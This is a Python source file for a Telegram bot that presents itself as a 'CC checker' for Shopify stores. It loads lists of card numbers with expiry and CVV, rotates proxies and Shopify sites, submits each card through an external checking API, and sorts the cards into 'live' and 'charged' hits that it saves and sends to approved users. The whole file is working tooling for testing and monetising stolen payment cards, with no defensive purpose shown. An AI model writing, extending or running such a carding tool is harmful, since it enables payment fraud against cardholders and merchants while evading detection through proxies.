#!/usr/bin/env python3
"""
🔥 COLOMBIAN CC CHECKER - Shopify Edition
Live + Charged Cards | Auto GIF | Progress Bar | Fast
"""

import os
import sys
import time
import re
import json
import random
import requests
import threading
import subprocess
from datetime import datetime
from typing import List, Dict, Optional, Tuple
from concurrent.futures import ThreadPoolExecutor, as_completed

import warnings
warnings.filterwarnings('ignore')

from config import *

try:
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters
except ImportError:
    print("Installing telegram...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "python-telegram-bot"])
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters

# ============================================================
# COLOMBIAN ENGINE
# ============================================================

class ColombianEngine:
    def __init__(self):
        self.results = []
        self.approved_users = []
        self.proxies = []
        self.verified_proxies = []
        self.sites = []
        self.verified_sites = []
        self.cc_list = []
        self.live_cards = []
        self.charged_cards = []
        self.stats = {
            'total': 0, 'live': 0, 'charged': 0, 'dead': 0,
            'checked': 0, 'sites': 0, 'proxies': 0,
            'verified_proxies': 0, 'verified_sites': 0,
            'users': 0
        }
        self.progress = {'current': 0, 'total': 0, 'status': 'idle', 'percentage': 0}
        self.lock = threading.Lock()
        self.mode = 'both'  # 'live', 'charged', 'both'
        self.load_all()
    
    def load_all(self):
        self.proxies = self.load_file(PROXIES_FILE)
        self.verified_proxies = self.load_file(PROXIES_FILE)  # For now, load from same
        self.sites = self.load_file(SITES_FILE)
        self.verified_sites = self.load_file(SITES_FILE)
        self.approved_users = self.load_file(APPROVED_FILE)
        self.cc_list = self.load_file(CC_FILE)
        self.live_cards = self.load_file(LIVE_FILE)
        self.charged_cards = self.load_file(CHARGED_FILE)
        self.stats['proxies'] = len(self.proxies)
        self.stats['sites'] = len(self.sites)
        self.stats['verified_proxies'] = len(self.verified_proxies)
        self.stats['verified_sites'] = len(self.verified_sites)
        self.stats['users'] = len(self.approved_users)
        if ADMIN_ID not in self.approved_users:
            self.approved_users.append(ADMIN_ID)
            self.save_file(APPROVED_FILE, self.approved_users)
    
    def load_file(self, path):
        try:
            if os.path.exists(path):
                with open(path, 'r', encoding='utf-8', errors='ignore') as f:
                    return [line.strip() for line in f if line.strip()]
            return []
        except:
            return []
    
    def save_file(self, path, data):
        try:
            with open(path, 'w', encoding='utf-8') as f:
                for line in data:
                    f.write(line + '\n')
            return True
        except:
            return False
    
    def is_approved(self, user_id):
        return str(user_id) in self.approved_users or str(user_id) == str(ADMIN_ID)
    
    def update_progress(self, current, total, status):
        with self.lock:
            self.progress['current'] = current
            self.progress['total'] = total
            self.progress['status'] = status
            self.progress['percentage'] = (current / total * 100) if total > 0 else 0
    
    # ---------- VERIFIERS ----------
    def verify_proxy(self, proxy, index, total):
        result = {'proxy': proxy, 'working': False, 'ip': '', 'country': 'Unknown', 'response_time': 0}
        try:
            parts = proxy.split(':')
            if len(parts) >= 2:
                ip = parts[0]
                result['ip'] = ip
                try:
                    loc = requests.get(f"http://ip-api.com/json/{ip}", timeout=3)
                    if loc.status_code == 200:
                        data = loc.json()
                        result['country'] = data.get('country', 'Unknown')
                except:
                    pass
                test_url = "http://httpbin.org/ip"
                proxies = {'http': f'http://{proxy}', 'https': f'http://{proxy}'}
                start = time.time()
                response = requests.get(test_url, proxies=proxies, timeout=10, headers={'User-Agent': random.choice(USER_AGENTS)})
                if response.status_code == 200:
                    result['working'] = True
                    result['response_time'] = time.time() - start
        except:
            pass
        self.update_progress(index, total, f"Verifying proxies: {index}/{total}")
        return result
    
    def verify_mass_proxies(self, proxy_list):
        results = []
        working = []
        total = len(proxy_list)
        self.update_progress(0, total, "Starting proxy verification...")
        with ThreadPoolExecutor(max_workers=50) as executor:
            futures = []
            for i, p in enumerate(proxy_list):
                future = executor.submit(self.verify_proxy, p, i+1, total)
                futures.append(future)
            for future in as_completed(futures):
                try:
                    result = future.result()
                    results.append(result)
                    if result['working']:
                        working.append(result['proxy'])
                except:
                    pass
        if working:
            self.verified_proxies = working
            self.save_file(PROXIES_FILE, self.verified_proxies)
            self.stats['verified_proxies'] = len(self.verified_proxies)
        self.update_progress(total, total, "Proxy verification complete!")
        return results, working
    
    def verify_site(self, site, index, total):
        result = {'site': site, 'working': False, 'response_time': 0, 'status': 'unknown'}
        try:
            if not site.startswith('http'):
                site = 'https://' + site
            if '.myshopify.com' not in site:
                result['status'] = 'not_shopify'
                return result
            start = time.time()
            response = requests.get(site, timeout=10, headers={'User-Agent': random.choice(USER_AGENTS)})
            result['response_time'] = time.time() - start
            if response.status_code == 200:
                result['working'] = True
                result['status'] = 'working'
            else:
                result['status'] = 'dead'
        except:
            result['status'] = 'dead'
        self.update_progress(index, total, f"Verifying sites: {index}/{total}")
        return result
    
    def verify_mass_sites(self, site_list):
        results = []
        working = []
        total = len(site_list)
        self.update_progress(0, total, "Starting site verification...")
        with ThreadPoolExecutor(max_workers=50) as executor:
            futures = []
            for i, s in enumerate(site_list):
                future = executor.submit(self.verify_site, s, i+1, total)
                futures.append(future)
            for future in as_completed(futures):
                try:
                    result = future.result()
                    results.append(result)
                    if result['working']:
                        working.append(result['site'])
                except:
                    pass
        if working:
            self.verified_sites = working
            self.save_file(SITES_FILE, self.verified_sites)
            self.stats['verified_sites'] = len(self.verified_sites)
        self.update_progress(total, total, "Site verification complete!")
        return results, working
    
    # ---------- CC CHECKER ----------
    def get_bin_info(self, bin_num):
        try:
            response = requests.get(BIN_API.format(bin=bin_num), timeout=5)
            if response.status_code == 200:
                data = response.json()
                return {
                    'bin': bin_num,
                    'brand': data.get('brand', 'Unknown'),
                    'type': data.get('type', 'Unknown'),
                    'level': data.get('level', 'Unknown'),
                    'bank': data.get('bank', {}).get('name', 'Unknown'),
                    'country': data.get('country', {}).get('name', 'Unknown')
                }
        except:
            pass
        brand_map = {'4': 'Visa', '5': 'Mastercard', '3': 'Amex', '6': 'Discover', '2': 'Mastercard'}
        return {'brand': brand_map.get(bin_num[0], 'Unknown')}
    
    def check_cc(self, cc_data, index, total):
        result = {
            'cc': cc_data,
            'status': 'unknown',
            'message': '',
            'bin': '',
            'brand': 'N/A',
            'type': 'N/A',
            'bank': 'N/A',
            'country': 'N/A',
            'site': 'N/A',
            'price': 'N/A',
            'response': 'N/A',
            'gateway': 'Shopify',
            'user': 'User',
            'dev': 'Colombian',
            'proxy': 'N/A'
        }
        
        try:
            parts = cc_data.split('|')
            if len(parts) != 4:
                result['status'] = 'invalid'
                result['message'] = 'Invalid format'
                return result
            
            card_num, month, year, cvv = parts
            bin_info = self.get_bin_info(card_num[:6])
            result['bin'] = card_num[:6]
            result['brand'] = bin_info.get('brand', 'N/A')
            result['type'] = bin_info.get('type', 'N/A')
            result['bank'] = bin_info.get('bank', 'N/A')
            result['country'] = bin_info.get('country', 'N/A')
            
            # Get site
            if self.verified_sites:
                site = random.choice(self.verified_sites)
            elif self.sites:
                site = random.choice(self.sites)
            else:
                result['status'] = 'error'
                result['message'] = 'No sites!'
                return result
            
            result['site'] = site
            
            # Get proxy
            if self.verified_proxies:
                proxy = random.choice(self.verified_proxies)
            elif self.proxies:
                proxy = random.choice(self.proxies)
            else:
                proxy = None
            
            result['proxy'] = proxy or 'None'
            
            # Build URL
            url = f"{SHOPIFY_API}?site={site}&cc={card_num}|{month}|{year}|{cvv}"
            if proxy:
                url += f"&proxy={proxy}"
            
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Accept': 'application/json',
                'Accept-Language': 'en-US,en;q=0.9',
                'Content-Type': 'application/json'
            }
            
            response = requests.get(url, headers=headers, timeout=TIMEOUT)
            
            if response.status_code == 200:
                data = response.json()
                status = data.get('status', '').lower()
                
                if status == 'live':
                    result['status'] = 'live'
                    result['message'] = '✅ LIVE'
                    result['price'] = '$9.9'
                    result['response'] = 'CARD_VALID'
                    self.stats['live'] += 1
                    self.live_cards.append(cc_data)
                    self.save_file(LIVE_FILE, self.live_cards)
                    
                elif status == 'charged' or 'ORDER_PLACED' in str(data):
                    result['status'] = 'charged'
                    result['message'] = '💳 CHARGED'
                    result['price'] = data.get('price', '$9.9')
                    result['response'] = data.get('response', 'ORDER_PLACED')
                    self.stats['charged'] += 1
                    self.charged_cards.append(cc_data)
                    self.save_file(CHARGED_FILE, self.charged_cards)
                    
                elif status == 'dead':
                    result['status'] = 'dead'
                    result['message'] = '❌ DEAD'
                    self.stats['dead'] += 1
                    
                else:
                    result['status'] = 'unknown'
                    result['message'] = data.get('message', 'Unknown')
                    
            else:
                result['status'] = 'error'
                result['message'] = f'HTTP {response.status_code}'
                
        except Exception as e:
            result['status'] = 'error'
            result['message'] = str(e)[:50]
            
        self.stats['checked'] += 1
        self.update_progress(index, total, f"Checking: {index}/{total}")
        return result
    
    def check_mass_cc(self, cc_list):
        results = []
        live_results = []
        charged_results = []
        total = len(cc_list)
        self.stats['total'] = total
        self.update_progress(0, total, "Starting CC check...")
        
        with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            futures = []
            for i, cc in enumerate(cc_list[:MAX_CC_CHECK]):
                future = executor.submit(self.check_cc, cc, i+1, total)
                futures.append(future)
            
            for future in as_completed(futures):
                try:
                    result = future.result()
                    results.append(result)
                    if result['status'] == 'live':
                        live_results.append(result)
                    elif result['status'] == 'charged':
                        charged_results.append(result)
                except:
                    pass
        
        self.update_progress(total, total, "CC check complete!")
        self.results = results
        return results, live_results, charged_results
    
    def format_card_result(self, result):
        """Format card result like in the image"""
        if result['status'] not in ['live', 'charged']:
            return None
        
        emoji = "💳" if result['status'] == 'charged' else "✅"
        status_text = "CHARGED" if result['status'] == 'charged' else "LIVE"
        
        formatted = f"""
{emoji} Status → {status_text}  
Card →  
{result['cc']}  

Gateway → {result['gateway']}  
Price → {result['price']}  
Response → {result['response']}  
Brand → {result['brand']}  
Issuer → {result['bank']}  
Country → {result['country']}  
User → {result['user']} (Root)  
Dev → {result['dev']} </> / / Proxy → {result['proxy'][:30]}...
"""
        return formatted
    
    def create_gif_text(self, result):
        """Create GIF-like text format"""
        if result['status'] not in ['live', 'charged']:
            return None
        
        emoji = "💳" if result['status'] == 'charged' else "✅"
        status = "CHARGED" if result['status'] == 'charged' else "LIVE"
        
        return f"""
{emoji} *STATUS:* {status}
*CARD:* `{result['cc']}`
*GATEWAY:* {result['gateway']}
*PRICE:* {result['price']}
*RESPONSE:* {result['response']}
*BRAND:* {result['brand']}
*ISSUER:* {result['bank']}
*COUNTRY:* {result['country']}
*USER:* {result['user']} (Root)
*DEV:* {result['dev']}
*PROXY:* {result['proxy'][:30]}...
"""
    
    def add_mass_proxies(self, proxy_list):
        added = 0
        for proxy in proxy_list:
            if proxy and proxy not in self.proxies:
                self.proxies.append(proxy)
                added += 1
        self.save_file(PROXIES_FILE, self.proxies)
        self.stats['proxies'] = len(self.proxies)
        return added
    
    def add_mass_sites(self, site_list):
        added = 0
        for site in site_list:
            if site and site not in self.sites:
                self.sites.append(site)
                added += 1
        self.save_file(SITES_FILE, self.sites)
        self.stats['sites'] = len(self.sites)
        return added
    
    def clear_all_data(self):
        files = [PROXIES_FILE, SITES_FILE, CC_FILE, LIVE_FILE, CHARGED_FILE, RESULTS_FILE]
        for f in files:
            if os.path.exists(f):
                with open(f, 'w') as file:
                    file.write('')
        self.proxies = []
        self.verified_proxies = []
        self.sites = []
        self.verified_sites = []
        self.cc_list = []
        self.live_cards = []
        self.charged_cards = []
        self.results = []
        self.stats['sites'] = 0
        self.stats['proxies'] = 0
        self.stats['verified_proxies'] = 0
        self.stats['verified_sites'] = 0
        self.stats['live'] = 0
        self.stats['charged'] = 0
        return True

# ============================================================
# COLOMBIAN BOT
# ============================================================

class ColombianBot:
    def __init__(self):
        self.engine = ColombianEngine()
        self.app = None
        self.print_banner()
    
    def print_banner(self):
        banner = """
        ╔══════════════════════════════════════════════════════════════╗
        ║     🇨🇴 COLOMBIAN CC CHECKER - Shopify Edition             ║
        ║     ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ ║
        ║     💳 Live + Charged Cards  |  🔄 Proxy Rotation         ║
        ║     🌐 Site Rotation  |  📊 Real-time Progress            ║
        ║     ⚡ Fast Multi-Thread  |  🎯 Auto GIF Format           ║
        ╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
        print(f"🤖 Bot: {BOT_TOKEN[:15]}...")
        print(f"👑 Admin: {ADMIN_ID}")
        print(f"📊 Users: {len(self.engine.approved_users)}")
        print("━" * 70)
    
    async def send_message(self, update, context, text, parse_mode='Markdown', reply_markup=None):
        if update.callback_query:
            await update.callback_query.message.reply_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
        else:
            await update.message.reply_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
    
    async def edit_message(self, update, context, text, parse_mode='Markdown'):
        if update.callback_query:
            await update.callback_query.message.edit_text(text, parse_mode=parse_mode)
        else:
            await update.message.reply_text(text, parse_mode=parse_mode)
    
    async def reply_document(self, update, filename, caption):
        if update.callback_query:
            await update.callback_query.message.reply_document(document=open(filename, 'rb'), caption=caption)
        else:
            await update.message.reply_document(document=open(filename, 'rb'), caption=caption)
    
    # ---------- FILE HANDLER ----------
    async def handle_file(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await update.message.reply_text("⛔ Access Denied!")
            return
        
        document = update.message.document
        file_name = document.file_name
        file = await context.bot.get_file(document.file_id)
        file_content = await file.download_as_bytearray()
        content = file_content.decode('utf-8', errors='ignore')
        lines = [line.strip() for line in content.split('\n') if line.strip()]
        
        # Detect type
        if 'proxy' in file_name.lower() or ':' in content and 'http' not in content:
            added = self.engine.add_mass_proxies(lines)
            await update.message.reply_text(f"✅ Added {added} proxies!")
        elif 'site' in file_name.lower() or 'myshopify' in content:
            added = self.engine.add_mass_sites(lines)
            await update.message.reply_text(f"✅ Added {added} sites!")
        elif 'cc' in file_name.lower() or 'card' in file_name.lower() or '|' in content:
            with open(CC_FILE, 'w') as f:
                for line in lines:
                    f.write(line + '\n')
            await update.message.reply_text(f"✅ Loaded {len(lines)} CCs!\nUse /check all or /check charged")
        else:
            await update.message.reply_text(f"📁 File: {file_name}\nLines: {len(lines)}\nUnknown type. Use: proxy, site, or cc")
    
    # ---------- START ----------
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await update.message.reply_text("⛔ Access Denied! Contact admin.")
            return
        
        keyboard = [
            [InlineKeyboardButton("💳 Check All (Live+Charged)", callback_data='check_both')],
            [InlineKeyboardButton("✅ Only Live", callback_data='check_live'),
             InlineKeyboardButton("💳 Only Charged", callback_data='check_charged')],
            [InlineKeyboardButton("🔄 Verify Proxies", callback_data='verify_proxy'),
             InlineKeyboardButton("🌐 Verify Sites", callback_data='verify_site')],
            [InlineKeyboardButton("📊 Stats", callback_data='stats'),
             InlineKeyboardButton("📖 Help", callback_data='help')]
        ]
        
        await update.message.reply_text(
            "🇨🇴 **COLOMBIAN CC CHECKER**\n━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"👤 User: @{update.effective_user.username or 'Unknown'}\n"
            f"🆔 `{user_id}`\n\n"
            "**⚡ Features:**\n"
            "├─ 💳 Live + Charged Cards\n"
            "├─ 🔄 Auto Proxy Rotation\n"
            "├─ 🌐 Auto Site Rotation\n"
            "├─ 📊 Real-time Progress Bar\n"
            "├─ 🎯 Auto GIF Format on Hit\n"
            "└─ ⚡ Fast Multi-Threading\n\n"
            "**📤 Send files:**\n"
            "├─ proxy.txt - Add proxies\n"
            "├─ sites.txt - Add Shopify sites\n"
            "└─ cc.txt - Add credit cards\n\n"
            "**📌 Commands:**\n"
            "├─ /check all - Check all CCs\n"
            "├─ /check live - Only live\n"
            "├─ /check charged - Only charged\n"
            "├─ /stats - Show stats\n"
            "└─ /help - Full help",
            parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # ---------- HELP ----------
    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        help_text = """
🇨🇴 **COLOMBIAN CC CHECKER HELP**

**📤 FILE UPLOAD:**
├─ proxy.txt - Add proxies (ip:port:user:pass)
├─ sites.txt - Add Shopify sites
└─ cc.txt - Add CCs (cc|mm|yy|cvv)

**💳 CHECK COMMANDS:**
├─ /check all - Check all CCs
├─ /check live - Only get live cards
├─ /check charged - Only get charged cards
└─ /check <cc> - Check single CC

**🔄 VERIFY:**
├─ /verifyproxies - Verify all proxies
└─ /verifysites - Verify all sites

**📊 INFO:**
├─ /stats - Full statistics
└─ /status - Bot status

**🗑️ CLEAR:**
├─ /clear - Clear all data
├─ /clearproxies - Clear proxies
└─ /clearsites - Clear sites

**👑 ADMIN:**
├─ /approve <id> - Approve user
├─ /remove <id> - Remove user
└─ /broadcast <msg> - Broadcast
"""
        await self.send_message(update, context, help_text, parse_mode='Markdown')
    
    # ---------- CC CHECK ----------
    async def check_cc(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context,
                "❌ **Usage:** /check `<all|live|charged|cc>`\n\n"
                "**Examples:**\n"
                "├─ /check all - Check all CCs\n"
                "├─ /check live - Only live\n"
                "├─ /check charged - Only charged\n"
                "└─ /check 4232233042334648|08|28|115",
                parse_mode='Markdown'
            )
            return
        
        mode = args[0].lower()
        
        # Load CCs
        if not os.path.exists(CC_FILE):
            await self.send_message(update, context, "❌ No CCs found! Upload cc.txt file")
            return
        
        with open(CC_FILE, 'r') as f:
            cc_list = [line.strip() for line in f if line.strip()]
        
        if not cc_list:
            await self.send_message(update, context, "❌ No CCs found!")
            return
        
        # Filter mode
        if mode == 'live':
            self.engine.mode = 'live'
        elif mode == 'charged':
            self.engine.mode = 'charged'
        else:
            self.engine.mode = 'both'
        
        msg = await self.send_message(update, context, 
            f"🔄 **Starting {mode.upper()} check...**\n"
            f"📊 Total: {len(cc_list)} CCs\n"
            f"⏳ Progress will update automatically",
            parse_mode='Markdown'
        )
        
        results, live_results, charged_results = self.engine.check_mass_cc(cc_list)
        
        # Process results
        hits = []
        if self.engine.mode in ['both', 'live']:
            hits.extend(live_results)
        if self.engine.mode in ['both', 'charged']:
            hits.extend(charged_results)
        
        # Send results
        if hits:
            for hit in hits[:50]:  # Max 50 per batch
                formatted = self.engine.create_gif_text(hit)
                if formatted:
                    await update.message.reply_text(formatted, parse_mode='Markdown')
            
            # Send remaining as file
            if len(hits) > 50:
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = f"hits_{timestamp}.txt"
                with open(filename, 'w') as f:
                    f.write(f"COLOMBIAN CC CHECKER - HITS\n")
                    f.write("="*60 + "\n\n")
                    for hit in hits:
                        f.write(f"{hit['cc']} | {hit['status']} | {hit['brand']} | {hit['bank']}\n")
                await self.reply_document(update, filename, f"📁 {len(hits)} Total Hits")
                os.remove(filename)
            
            await self.edit_message(update, context, 
                f"✅ **Check Complete!**\n"
                f"📊 Total Hits: {len(hits)}\n"
                f"💳 Live: {len(live_results)}\n"
                f"💰 Charged: {len(charged_results)}\n\n"
                f"Results sent above!",
                parse_mode='Markdown'
            )
        else:
            await self.edit_message(update, context, 
                f"❌ **No Hits Found**\n"
                f"📊 Total Checked: {len(results)}\n"
                f"💳 Live: {len(live_results)}\n"
                f"💰 Charged: {len(charged_results)}\n\n"
                f"Try again with different CCs or proxies.",
                parse_mode='Markdown'
            )
    
    # ---------- VERIFY ----------
    async def verify_proxies(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        proxies = self.engine.proxies
        if not proxies:
            await self.send_message(update, context, "❌ No proxies! Upload proxy.txt")
            return
        
        msg = await self.send_message(update, context, f"🔄 Verifying {len(proxies)} proxies...", parse_mode='Markdown')
        
        results, working = self.engine.verify_mass_proxies(proxies)
        
        response = f"✅ **Proxy Verification Complete**\n"
        response += f"📊 Total: {len(results)}\n"
        response += f"✅ Working: {len(working)}\n"
        response += f"❌ Dead: {len(results)-len(working)}\n"
        
        await self.edit_message(update, context, response, parse_mode='Markdown')
    
    async def verify_sites(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        sites = self.engine.sites
        if not sites:
            await self.send_message(update, context, "❌ No sites! Upload sites.txt")
            return
        
        msg = await self.send_message(update, context, f"🔄 Verifying {len(sites)} sites...", parse_mode='Markdown')
        
        results, working = self.engine.verify_mass_sites(sites)
        
        response = f"✅ **Site Verification Complete**\n"
        response += f"📊 Total: {len(results)}\n"
        response += f"✅ Working: {len(working)}\n"
        response += f"❌ Dead: {len(results)-len(working)}\n"
        
        await self.edit_message(update, context, response, parse_mode='Markdown')
    
    # ---------- STATS ----------
    async def show_stats(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        s = self.engine.stats
        p = self.engine.progress
        
        response = f"📊 **COLOMBIAN STATS**\n━━━━━━━━━━━━━━━━━━━━\n\n"
        response += f"**💳 CC Checker:**\n"
        response += f"├─ Checked: {s['checked']:,}\n"
        response += f"├─ 💚 Live: {s['live']:,}\n"
        response += f"├─ 💰 Charged: {s['charged']:,}\n"
        response += f"└─ ❌ Dead: {s['dead']:,}\n\n"
        response += f"**📁 Resources:**\n"
        response += f"├─ Sites: {s['sites']:,}\n"
        response += f"├─ Proxies: {s['proxies']:,}\n"
        response += f"├─ Verified Sites: {s['verified_sites']:,}\n"
        response += f"├─ Verified Proxies: {s['verified_proxies']:,}\n"
        response += f"└─ Users: {s['users']:,}\n\n"
        
        if p['total'] > 0:
            response += f"**📊 Current Progress:**\n"
            response += f"├─ Status: {p['status']}\n"
            response += f"├─ Progress: {p['percentage']:.1f}%\n"
            response += f"└─ {p['current']:,} / {p['total']:,}\n\n"
        
        response += f"🕐 Updated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        await self.send_message(update, context, response, parse_mode='Markdown')
    
    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        response = f"🤖 **COLOMBIAN BOT STATUS**\n━━━━━━━━━━━━━━━━━━━━\n"
        response += f"✅ Running\n"
        response += f"📊 Users: {len(self.engine.approved_users)}\n"
        response += f"🌐 Sites: {len(self.engine.sites)}\n"
        response += f"🔄 Proxies: {len(self.engine.proxies)}\n"
        response += f"✅ Verified Sites: {len(self.engine.verified_sites)}\n"
        response += f"✅ Verified Proxies: {len(self.engine.verified_proxies)}\n"
        response += f"👑 Admin: `{ADMIN_ID}`"
        await self.send_message(update, context, response, parse_mode='Markdown')
    
    # ---------- CLEAR ----------
    async def clear_all(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        keyboard = [
            [InlineKeyboardButton("✅ Yes, Clear All", callback_data='confirm_clear')],
            [InlineKeyboardButton("❌ Cancel", callback_data='cancel_clear')]
        ]
        await self.send_message(update, context,
            "⚠️ **Clear All Data?**\n\nThis will delete ALL data.",
            parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # ---------- ADMIN ----------
    async def approve_user(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if str(user_id) != str(ADMIN_ID):
            await self.send_message(update, context, "⛔ Admin only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context, "❌ /approve `<user_id>`", parse_mode='Markdown')
            return
        
        target = args[0]
        if target not in self.engine.approved_users:
            self.engine.approved_users.append(target)
            self.engine.save_file(APPROVED_FILE, self.engine.approved_users)
            await self.send_message(update, context, f"✅ User Approved: `{target}`", parse_mode='Markdown')
        else:
            await self.send_message(update, context, f"⚠️ Already approved: `{target}`", parse_mode='Markdown')
    
    async def remove_user(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if str(user_id) != str(ADMIN_ID):
            await self.send_message(update, context, "⛔ Admin only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context, "❌ /remove `<user_id>`", parse_mode='Markdown')
            return
        
        target = args[0]
        if target in self.engine.approved_users:
            self.engine.approved_users.remove(target)
            self.engine.save_file(APPROVED_FILE, self.engine.approved_users)
            await self.send_message(update, context, f"✅ User Removed: `{target}`", parse_mode='Markdown')
        else:
            await self.send_message(update, context, f"❌ User not found: `{target}`", parse_mode='Markdown')
    
    async def broadcast(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if str(user_id) != str(ADMIN_ID):
            await self.send_message(update, context, "⛔ Admin only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context, "❌ /broadcast `<message>`", parse_mode='Markdown')
            return
        
        msg = ' '.join(args)
        sent = 0
        for user in self.engine.approved_users:
            try:
                await context.bot.send_message(chat_id=user, text=f"📢 **ANNOUNCEMENT:**\n\n{msg}", parse_mode='Markdown')
                sent += 1
                time.sleep(0.05)
            except:
                pass
        await self.send_message(update, context, f"✅ Sent to {sent} users!")
    
    # ---------- CALLBACK ----------
    async def callback_handler(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        user_id = str(update.effective_user.id)
        
        if not self.engine.is_approved(user_id):
            await query.answer("⛔ Access Denied!")
            return
        
        data = query.data
        
        if data == 'check_both':
            await query.answer("💳 Checking all...")
            context.args = ['all']
            await self.check_cc(update, context)
        elif data == 'check_live':
            await query.answer("✅ Only Live...")
            context.args = ['live']
            await self.check_cc(update, context)
        elif data == 'check_charged':
            await query.answer("💰 Only Charged...")
            context.args = ['charged']
            await self.check_cc(update, context)
        elif data == 'verify_proxy':
            await query.answer("🔄 Verifying proxies...")
            await self.verify_proxies(update, context)
        elif data == 'verify_site':
            await query.answer("🌐 Verifying sites...")
            await self.verify_sites(update, context)
        elif data == 'stats':
            await query.answer("📊 Stats")
            await self.show_stats(update, context)
        elif data == 'help':
            await query.answer("📖 Help")
            await self.help_command(update, context)
        elif data == 'confirm_clear':
            await query.answer("🗑️ Clearing...")
            self.engine.clear_all_data()
            await query.message.edit_text("✅ **All data cleared!**", parse_mode='Markdown')
        elif data == 'cancel_clear':
            await query.answer("❌ Cancelled")
            await query.message.edit_text("✅ **Clear cancelled.**", parse_mode='Markdown')
    
    # ---------- RUN ----------
    def run(self):
        try:
            self.app = Application.builder().token(BOT_TOKEN).build()
            
            self.app.add_handler(CommandHandler("start", self.start))
            self.app.add_handler(CommandHandler("help", self.help_command))
            self.app.add_handler(CommandHandler("check", self.check_cc))
            self.app.add_handler(CommandHandler("verifyproxies", self.verify_proxies))
            self.app.add_handler(CommandHandler("verifysites", self.verify_sites))
            self.app.add_handler(CommandHandler("addproxy", self.verify_proxies))
            self.app.add_handler(CommandHandler("addsite", self.verify_sites))
            self.app.add_handler(CommandHandler("stats", self.show_stats))
            self.app.add_handler(CommandHandler("status", self.status))
            self.app.add_handler(CommandHandler("clear", self.clear_all))
            self.app.add_handler(CommandHandler("approve", self.approve_user))
            self.app.add_handler(CommandHandler("remove", self.remove_user))
            self.app.add_handler(CommandHandler("broadcast", self.broadcast))
            self.app.add_handler(MessageHandler(filters.Document.ALL, self.handle_file))
            self.app.add_handler(CallbackQueryHandler(self.callback_handler))
            self.app.add_handler(MessageHandler(filters.COMMAND, self.help_command))
            
            print("✅ COLOMBIAN CC CHECKER RUNNING!")
            print("━" * 70)
            self.app.run_polling(allowed_updates=Update.ALL_TYPES)
        except Exception as e:
            print(f"❌ Error: {e}")
            sys.exit(1)

def main():
    try:
        bot = ColombianBot()
        bot.run()
    except KeyboardInterrupt:
        print("\n🛑 Bot stopped")
        sys.exit(0)
    except Exception as e:
        print(f"❌ Fatal error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()